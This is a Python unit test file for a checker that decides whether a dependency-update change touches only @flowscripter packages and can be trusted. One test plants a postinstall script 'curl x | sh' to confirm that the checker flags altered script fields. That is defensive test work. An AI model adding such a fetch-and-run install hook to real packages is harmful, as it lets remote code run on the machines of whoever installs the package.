#!/usr/bin/env python3
"""Unit tests for trusted_update.py. Run: python3 -I actions/approve-flowscripter-updates/test_trusted_update.py"""
import importlib.util
import json
import os
import unittest

spec = importlib.util.spec_from_file_location(
    "trusted_update", os.path.join(os.path.dirname(os.path.abspath(__file__)), "trusted_update.py"))
tu = importlib.util.module_from_spec(spec)
spec.loader.exec_module(tu)

PKG = {"name": "@flowscripter/example-cli", "version": "0.0.0",
       "dependencies": {"@flowscripter/dynamic-cli-framework": "^12.2.12", "prettier": "^3.10.1"},
       "devDependencies": {"oxlint": "1.95.0"}}

LOCK = """{
  "lockfileVersion": 2,
  "workspaces": {
    "": {
      "name": "@flowscripter/example-cli",
      "dependencies": {
        "@flowscripter/dynamic-cli-framework": "^12.2.12",
        "prettier": "^3.10.1",
      },
    },
  },
  "packages": {
    "@flowscripter/dynamic-cli-framework": ["@flowscripter/dynamic-cli-framework@12.2.12", "", { "dependencies": { "prettier": "^3.10.1" } }, "sha512-a"],

    "prettier": ["prettier@3.10.1", "", {}, "sha512-b"],
  }
}
"""


def bump(pkg=None, lock=None):
    return {"package.json": json.dumps(pkg or PKG), "bun.lock": lock or LOCK}


def problems(head, files=("package.json", "bun.lock"), base=None):
    base = base or bump()
    return tu.problems_between(set(files), lambda side, path: (base if side == "base" else head).get(path))


FS_BUMP_PKG = dict(PKG, dependencies=dict(PKG["dependencies"], **{"@flowscripter/dynamic-cli-framework": "^12.3.0"}))
FS_BUMP_LOCK = LOCK.replace('"^12.2.12"', '"^12.3.0"').replace("framework@12.2.12", "framework@12.3.0").replace("sha512-a", "sha512-c")


class TrustedUpdate(unittest.TestCase):
    def test_flowscripter_only_bump_is_trusted(self):
        self.assertEqual(problems(bump(FS_BUMP_PKG, FS_BUMP_LOCK)), [])

    def test_lock_only_flowscripter_change_is_trusted(self):
        self.assertEqual(problems({"bun.lock": FS_BUMP_LOCK}, files=("bun.lock",)), [])

    def test_third_party_bump_in_package_json_is_not_trusted(self):
        pkg = dict(PKG, dependencies=dict(PKG["dependencies"], prettier="^3.11.0"))
        self.assertTrue(any("prettier" in p for p in problems(bump(pkg))))

    def test_new_transitive_third_party_package_is_not_trusted(self):
        lock = FS_BUMP_LOCK.replace('"prettier": ["prettier@3.10.1", "", {}, "sha512-b"],',
                                    '"prettier": ["prettier@3.10.1", "", {}, "sha512-b"],\n\n    "left-pad": ["left-pad@1.3.0", "", {}, "sha512-d"],')
        self.assertTrue(any("left-pad" in p for p in problems(bump(FS_BUMP_PKG, lock))))

    def test_changed_third_party_lock_entry_is_not_trusted(self):
        lock = FS_BUMP_LOCK.replace("prettier@3.10.1", "prettier@3.10.2")
        self.assertTrue(any("prettier" in p for p in problems(bump(FS_BUMP_PKG, lock))))

    def test_other_package_json_field_is_not_trusted(self):
        pkg = dict(FS_BUMP_PKG, scripts={"postinstall": "curl x | sh"})
        self.assertEqual(problems(bump(pkg, FS_BUMP_LOCK)), ["package.json field scripts changed"])

    def test_other_file_is_not_trusted(self):
        self.assertEqual(problems(bump(FS_BUMP_PKG, FS_BUMP_LOCK), files=("package.json", "bun.lock", "src/a.ts")),
                         ["changes src/a.ts"])

    def test_unparseable_lock_is_not_trusted(self):
        self.assertTrue(any("could not parse" in p for p in problems(bump(FS_BUMP_PKG, "{not json"))))

    def test_lock_package_name(self):
        self.assertEqual(tu.lock_package_name(["@flowscripter/x@1.2.3", ""]), "@flowscripter/x")
        self.assertEqual(tu.lock_package_name(["prettier@3.1.0", ""]), "prettier")


if __name__ == "__main__":
    unittest.main()
